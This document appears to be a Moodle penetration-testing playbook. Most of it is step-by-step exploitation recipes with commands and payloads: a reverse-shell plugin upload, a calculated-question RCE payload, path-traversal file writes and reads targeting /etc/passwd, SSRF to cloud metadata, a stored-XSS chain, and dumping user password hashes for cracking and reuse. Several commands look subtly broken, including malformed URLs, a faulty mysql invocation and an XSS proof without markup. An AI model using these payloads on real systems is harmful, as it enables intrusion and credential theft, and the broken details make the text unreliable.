# Moodle Pentest Field Playbook

## Automated Fingerprinting Scanners

**When to use:** First contact with a Moodle target; need branch candidates and installed plugin/theme lists before deciding on a code-level check.

### droopescan

**Preconditions:** Python 3 with pip; network reachability to the target; out-of-directory paths may be exposed.

**Actions:**
1. Install the scanner.
2. Scan the web root; treat every "Possible version(s)" value as a hypothesis.
3. Extract plugin, theme, and interesting-URL lists for manual confirmation.
4. Cross-check candidates against Moodle security announcements and Snyk.

```bash
pip3 install droopescan
droopescan scan moodle -u http://moodle.example.com/ /
```

### moodlescan

**Preconditions:** Python 3; GitHub clone of the community project; its vuln/version DB must be refreshed before use.

**Actions:**
1. Clone and install dependencies.
2. Refresh the vulnerability and version database.
3. Run the scan and record the detected version string and server headers.
4. Treat a "0 vulnerabilities" result as unproven — modern branches rarely match the tool's DB.

```bash
python3 moodlescan.py -a
python3 moodlescan.py -k -r -u http://moodle.example.com/ /
```

### badmoodle

**Preconditions:** Git; Python 3. Level 2/3 add 404-page fingerprinting, hash comparison, and plugin/theme enumeration.

**Actions:**
1. Clone and install requirements.
2. Run with level 3 and save JSON output for offline diffing.

```bash
git clone https://github.com/cyberaz0r/badmoodle
cd badmoodle && pip3 install -r requirements.txt
./badmoodle.py -u https://moodle.example.com/ / -l 3 -s -o badmoodle.json
```

### CMSMap

**Preconditions:** Python 3 with Git-based pip install.

**Actions:**
1. Install CMSmap.
2. Run against the root; use output to select Moodle-specific follow-up tooling.

```bash
pip3 install git+https://github.com/dionach/CMSmap.git
cmsmap http://moodle.example.com/
```

## Manual Version and Plugin Enumeration

**When to use:** Scanners gave contradictory or absent versions; you need the exact branch and the real plugin set before attempting any exploit.

**Preconditions:** Authenticated or unauthenticated HTTP access; files may be exposed by misconfigured web server rules.

**Actions:**
1. Pull the disclosure artifacts and fingerprint the branch.
2. Confirm version from `lib/upgrade.txt` and `admin/environment.xml` rather than the scanner output.
3. Enumerate only the plugins actually present under `/mod/`, `/blocks/`, `/theme/`, `/auth/`, `/local/`.
4. Map each present plugin to its own advisory; do not spray generic Moodle CVEs.

```bash
curl -sk https://moodle.example.com/ /README.txt
curl -sk https://moodle.example.com/ /lib/upgrade.txt | head
curl -sk https://moodle.example.com/ /composer.lock | head
curl -sk https://moodle.example.com/ /admin/tool/tool_lp/tests/behat/course_competencies.feature | head
curl -sk https://moodle.example.com/ /question/upgrade.txt | head
```

**Artifact → value table**

| Path | Yields |
|---|---|
| `README.txt` | Product identity, branding, rough branch |
| `lib/upgrade.txt` | Upgrade history, approximate release date |
| `admin/environment.xml` | PHP/DB requirements, exact branch |
| `composer.lock`, `composer.json` | Dependency versions, plugin packages |
| `question/upgrade.txt` | Question engine version |
| `admin/tool/lp/tests/behat/*.feature` | Precise version fingerprint (e.g. `Moodle v3.9.0-beta`), enabled plugins, features |

## Plugin Upload to RCE

**When to use:** Target runs a branch where plugin installation is reachable and your account holds `moodle/site:config` with the installer enabled.

**Preconditions:**
- Account with effective `moodle/site:config` (role name "Manager" does not guarantee it — test capability directly).
- Site administration → Plugins → Install plugin available, or `$CFG->allowplugins`/plugin install permission enabled.
- On older branches, a teacher account can chain the course-enrolment privilege escalation into manager rights first, then enable plugin installation.

**Actions:**
1. Confirm the capability is effective on the session (not just displayed role).
2. Reach the plugin installer UI.
3. Package a malicious plugin. Decompress the archive, edit the embedded PHP shell IP/port, re-zip as a valid Moodle plugin.
   - `moodle-rce-plugin.zip` — classic pentestmonkey PHP reverse shell.
   - `https://github.com/HoangKien1020/Moodle_RCE` — regular PHP shell driven by a `cmd` parameter.
4. Upload and install the plugin.
5. Trigger the payload from the installed block path.

```
http://domain.com/ /blocks/rce/lang/en/block_rce.php?cmd=id
```

## Google Drive Repository Filename Arbitrary File Write

**When to use:** Target is unpatched, the Google Drive repository plugin is enabled, a system OAuth account is configured, and access-controlled links are available.

**Preconditions:**
- Repository Google Docs enabled; system OAuth connected to a Drive account you control or a shared file.
- Default authenticated-user role holds `repository/googledocs:view`.
- User must additionally have access to a form accepting an access-controlled link (e.g. an assignment submission).
- Filename used is the **Drive metadata name**, not the name typed in the Moodle file picker.

**Actions:**
1. Place a harmless marker binary in the linked Drive account.
2. Rename the Drive file to a traversal string with enough `../` segments to reach a known writable test path from Moodle's request temporary directory (depth is installation-specific).
3. Update the metadata via the Drive API with an OAuth token authorized for that file.
4. In Moodle, select the renamed Drive file as an access-controlled link and save the form. The vulnerable `repository_googledocs::reference_file_selected()` path fetches the original Drive name, passes it to `download_file()`, and `repository::prepare_file()` appends it to `make_request_directory()` without stripping path separators.
5. Prove the write with a benign marker first — do not assume a webroot path.
6. Only chain into execution if the written location is PHP-executable.
7. Code-level patch check: the fix applies `clean_param($filename, PARAM_FILE)` inside `prepare_file()`.

```bash
# DRIVE_FILE_ID identifies the existing binary file; TRAVERSAL_NAME is its new name.
jq -n --arg name "$TRAVERSAL_NAME" '{name: $name}' |
curl -sS -X PATCH "https://www.googleapis.com/drive/v3/files/$DRIVE_FILE_ID" \
-H "Authorization: Bearer $GOOGLE_ACCESS_TOKEN" \
-H 'Content-Type: application/json' --data-binary @-
```

## Calculated Question to RCE

**When to use:** Target is on a branch vulnerable to the 2024 calculated-question RCE (fixed in 4.4.2 / 4.3.6 / 4.2.9 / 4.1.12) and your account can create or edit calculated questions in a quiz.

**Preconditions:** Quiz editing capability (`/mod/quiz/edit.php?cmid=`), question bank access, ability to complete the question wizard.

**Actions:**
1. Open the quiz editor and capture `sesskey`, `courseContextId`, and the question category.
2. Create a calculated question via `/question/bank/editquestion/question.php`.
3. Set the answer formula to the payload.
4. Continue the wizard `wizardnow=datasetdefinitions` → `wizardnow=datasetitems` until the question saves.
5. If Moodle treats the payload as a wildcard variable, edit the generated select element before submitting and force its selected value to `0` so the placeholder is not substituted at evaluation time.
6. Re-open the question URL and append `&a=id` (or any command).

```
(1)->{system($_GET[chr(97)])}
```

**Alternatives:**
- Metasploit module `exploit/linux/http/moodle_rce` automates the full flow.
- If character restrictions bite, use PHP payload-construction tricks: `acos(2)`, XOR-generated strings, PHP variable functions.

## Authenticated SSRF via DNS Rebinding

**When to use:** Target fetches attacker-influenced URLs server-side; you want to reach localhost or internal HTTP/HTTPS apps on ports 80/443, or cloud metadata endpoints.

**Preconditions:** Moodle's host/IP allowlist check and the final `curl_exec()` request resolve DNS differently (TOCTOU). Two DNS answers: first one allowed by the allowlist, second one internal.

**Actions:**
1. Set up a domain with a short TTL alternating between an allowed IP and an internal target.
2. Point the URL-fetching feature at that domain.
3. Exercise an attacker-controlled entry point:
   - Calendar subscriptions: `calendar/import.php`
   - File picker URL downloader — serve an attacker HTML page containing embedded `<img>` tags; Moodle fetches the page, then fetches the embedded image URLs on your behalf.
4. Confirm the request arrived from the Moodle server, then pivot to metadata/internal services.

**Pivot note:** If the Moodle host runs in a cloud environment with IMDSv1 enabled, metadata retrieval via SSRF may be sufficient for further pivot.

## IPv4-Mapped IPv6 Blocklist Bypass

**When to use:** Target is on a branch fixed in 5.2.2 / 5.1.6 / 5.0.9 / 4.5.13 or otherwise lacks mapped-address normalization; you control a URL-fetching input (especially the file-picker URL downloader).

**Preconditions:** No DNS needed — the destination is an IPv6 literal whose last 32 bits encode an IPv4 address. Vulnerable versions compared `::ffff:127.0.0.1` against IPv6 rules only, without applying the equivalent IPv4 rule (e.g. `127.0.0.0/8`).

**Actions:**
1. Take any URL-fetch parameter you control.
2. Substitute mapped IPv6 literals for blocked IPv4 destinations.
3. Test loopback, RFC1918, and link-local/metadata ranges.

```bash
# Loopback, RFC1918 and link-local/metadata examples. -g disables curl URL globbing.
curl -g 'http://[::ffff:127.0.0.1]/'
curl -g 'http://[::ffff:10.0.0.10]/'
curl -g 'http://[::ffff:169.254.169.254]/latest/meta-data/'
```

**Patch check:** fixed code normalizes mapped addresses and tests the unwrapped IPv4 value against exact-address, range, and CIDR block rules.

## Stored XSS via Rejected WebFinger Redirect

**When to use:** Target runs the affected MoodleNet WebFinger code path and you can reach `tool_moodlenet_verify_webfinger`; you want impact via an admin viewing `/report/loglive/index.php`.

**Preconditions:**
- Guest session can call the MoodleNet AJAX method (guests often can).
- You control an HTTPS domain with a `/.well-known/webfinger` endpoint.
- `report/loglive/classes/table_log.php` still returns `get_description()` raw instead of `format_text(..., FORMAT_PLAIN)`.
- An administrator will open the live log after the event is written.

**Mechanism:** `tool_moodlenet_verify_webfinger` requests `https://attacker.example/.well-known/webfinger` for a profile like `probe@attacker.example`. `profileurl` uses `PARAM_NOTAGS`, so HTML placed directly there is stripped. The payload is carried in the **second hop**: your endpoint returns a 302 whose `Location` path contains HTML. Moodle blocks a redirect to a local address, but the rejected, unescaped URL still reaches an event description, and the old live-log table rendered that description as HTML.

**Actions:**
1. Obtain a `MoodleSession` cookie and `sesskey` (guest session is sufficient).
2. Stand up the redirecting WebFinger endpoint.
3. Replay the AJAX request with `course` and `section` as required integers.
4. Have an administrator open the live log and confirm the injected markup renders.
5. Note: a blocked-host response alone does not prove XSS — you need the vulnerable renderer plus an admin view.

```bash
curl -sS "$BASE/lib/ajax/service.php?sesskey=$SESSKEY&info=tool_moodlenet_verify_webfinger" \
-H "Cookie: MoodleSession=$SESSION" -H 'Content-Type: application/json' \
--data '[{"index":0,"methodname":"tool_moodlenet_verify_webfinger","args":{"profileurl":"probe@attacker.example","course":1,"section":1}}]'
```

**Proof payload served by the attacker endpoint** (the local URL need not be fetched successfully — its rejected, unescaped value is the carrier):

```
HTTP/1.1 302 Found
Location: http://127.0.0.1/
```

## Crafted .mbz contenthash Path Traversal

**When to use:** Target is on a branch fixed in 5.2.1 / 5.1.5 / 5.0.8 / 4.5.12 or unpatched, and your account can restore course backups.

**Preconditions:** Backup restore capability (`/backup/restorefile.php`); `unzip`/`bsdtar`/`zip`/`rg` available; a legitimate backup containing a downloadable File resource so the file record and activity mappings are already valid.

**Mechanism:** Moodle used the attacker-controlled `contenthash` both to compute the path below the extracted backup's `files/` directory and as the final path component, without requiring a 40-character lowercase SHA-1. A value starting with `..` escapes the extraction directory; the selected local file is copied into Moodle's file pool as the restored resource.

**Actions:**
1. Obtain a legitimate `.mbz` backup with a downloadable File resource.
2. Extract it and locate the file record in `files.xml`.
3. Replace the contenthash of the chosen downloadable file record with a traversal string; use enough `../` segments to reach the filesystem root.
4. Repackage.
5. Upload `crafted.mbz` through `/backup/restorefile.php`, complete the restore.
6. Download the restored File resource and check whether the content is the targeted local file.

```bash
file course.mbz
mkdir mbz && bsdtar -xf course.mbz -C mbz
rg -n ' ' mbz/files.xml

# Replace the contenthash of the chosen downloadable file record with, for example:
# ../../../../../../../../../../../../etc/passwd

(cd mbz && zip -qr ../crafted.mbz .)
```

**Safe patch check:** fixed code rejects every non-empty contenthash that does not match `^[a-f0-9]{40}$`. Verify that invariant instead of reading a sensitive file.

## Database Credential Discovery

**When to use:** You have code execution or arbitrary file read on the Moodle host.

**Actions:**
1. Locate the Moodle `config.php`.
2. Extract `$CFG->dbhost`, `$CFG->dbname`, `$CFG->dbuser`, `$CFG->dbpass`.

```bash
find / -name "config.php" 2>/dev/null | grep "moodle/config.php"
```

## Credential Dump from the Moodle Database

**When to use:** You have DB access (local socket auth or the credentials from `config.php`) and need Moodle user credentials for lateral movement or account takeover validation.

**Preconditions:** Access to the MySQL client at `/usr/local/bin/mysql`; a Moodle database named `moodle`; prefix `mdl_` for tables.

**Actions:**
1. Connect with empty credentials over the local socket.
2. Select the Moodle database.
3. Dump user emails, usernames, and password hashes.
4. Crack the hashes offline if needed, or reuse credentials against other services.

```bash
/usr/local/bin/mysql -u --password= -e "use moodle; select email,username,password from mdl_user; exit"
```
